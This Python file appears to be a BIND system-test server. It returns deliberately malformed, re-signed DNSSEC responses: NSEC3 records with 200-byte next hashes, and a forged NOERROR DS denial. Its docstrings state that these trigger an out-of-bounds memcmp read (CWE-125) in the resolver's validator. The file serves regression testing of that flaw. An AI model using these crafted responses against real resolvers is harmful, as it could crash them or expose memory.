# Copyright (C) Internet Systems Consortium, Inc. ("ISC")
#
# SPDX-License-Identifier: MPL-2.0
#
# This Source Code Form is subject to the terms of the Mozilla Public
# License, v. 2.0. If a copy of the MPL was not distributed with this
# file, you can obtain one at https://mozilla.org/MPL/2.0/.
#
# See the COPYRIGHT file distributed with this work for additional
# information regarding copyright ownership.

from collections.abc import AsyncGenerator
from typing import cast

from dns.rdtypes.ANY.NSEC3 import NSEC3

import dns.flags
import dns.name
import dns.rcode
import dns.rdataclass
import dns.rdatatype
import dns.rrset

from isctest.asyncserver import AsyncDnsServer, QueryContext, ResponseHandler
from isctest.asyncserver.actions import DnsResponseSend
from isctest.asyncserver.matchers import Flags, Qtype
from isctest.zone import Nsec3Params


def overrun_nsec3_next(nsec3_rdata: NSEC3, next_length: int = 200) -> NSEC3:
    """
    A copy of an NSEC3 record's data with the next hash zero-padded to
    'next_length' bytes.
    """
    padded_next = nsec3_rdata.next.ljust(next_length, b"\0")
    return cast(NSEC3, nsec3_rdata.replace(next=padded_next))


class BrokenProofHandler(ResponseHandler):
    """
    Overrun the next hash of an NSEC3 in the denial of an address query,
    other than the one matching the apex, and re-sign it.  The proof
    breaks, which forces the resolver into proveunsecure() and a DS fetch.
    """

    matcher = Qtype(dns.rdatatype.A, dns.rdatatype.AAAA) & Flags(dns.flags.DO)

    async def get_responses(
        self, qctx: QueryContext
    ) -> AsyncGenerator[DnsResponseSend, None]:
        assert qctx.zone
        assert qctx.zone.origin
        nsec3 = Nsec3Params.from_zone(qctx.zone)
        apex_owner = nsec3.owner(qctx.zone.origin, origin=qctx.zone.origin)
        nsec3_rrset = next(
            (
                rrset
                for rrset in qctx.response.authority
                if rrset.rdtype == dns.rdatatype.NSEC3 and rrset.name != apex_owner
            ),
            None,
        )
        assert nsec3_rrset
        rrsig_rrset = qctx.response.get_rrset(
            qctx.response.authority,
            nsec3_rrset.name,
            dns.rdataclass.IN,
            dns.rdatatype.RRSIG,
            dns.rdatatype.NSEC3,
        )
        assert rrsig_rrset

        broken_rdata = overrun_nsec3_next(cast(NSEC3, nsec3_rrset[0]))
        nsec3_rrset.clear()
        nsec3_rrset.add(broken_rdata)
        rrsig_rrset.clear()
        rrsig_rrset.update(qctx.sign(nsec3_rrset))

        yield DnsResponseSend(qctx.response)


class CraftedDsDenialHandler(ResponseHandler):
    """
    Answer the DS fetch with NXDOMAIN rewritten to NOERROR, so that DS
    validation succeeds via the opt-out proof, and with a crafted NSEC3
    added: one with the zone's parameters and a 200-byte next hash, owned
    by the lowest possible hash.  The negative cache keeps NSEC3 records in
    hash order, so is_insecure_referral() reaches the crafted one before
    the proof and memcmp() reads past the validator's buffer (CWE-125).
    """

    matcher = Qtype(dns.rdatatype.DS)

    LOWEST_NSEC3_HASH = "0" * 32

    async def get_responses(
        self, qctx: QueryContext
    ) -> AsyncGenerator[DnsResponseSend, None]:
        assert qctx.response.rcode() == dns.rcode.NXDOMAIN, "expected an opt-out denial"
        qctx.response.set_rcode(dns.rcode.NOERROR)

        assert qctx.zone
        assert qctx.zone.origin
        nsec3 = Nsec3Params.from_zone(qctx.zone)
        apex_nsec3_owner = nsec3.owner(qctx.zone.origin, origin=qctx.zone.origin)
        apex_nsec3 = qctx.zone.find_rdataset(apex_nsec3_owner, dns.rdatatype.NSEC3)

        crafted_rrset_owner = dns.name.from_text(
            self.LOWEST_NSEC3_HASH, origin=qctx.zone.origin
        )
        crafted_rdata = overrun_nsec3_next(
            nsec3.rdata(
                next_name=qctx.zone.origin,
                types=[dns.rdatatype.A, dns.rdatatype.RRSIG],
                optout=nsec3.optout,
            )
        )
        crafted_rrset = dns.rrset.from_rdata(
            crafted_rrset_owner, apex_nsec3.ttl, crafted_rdata
        )

        qctx.response.authority.append(crafted_rrset)
        qctx.response.authority.append(qctx.sign(crafted_rrset))

        yield DnsResponseSend(qctx.response)


def main() -> None:
    server = AsyncDnsServer()
    server.install_response_handlers(
        BrokenProofHandler(),
        CraftedDsDenialHandler(),
    )
    server.run()


if __name__ == "__main__":
    main()
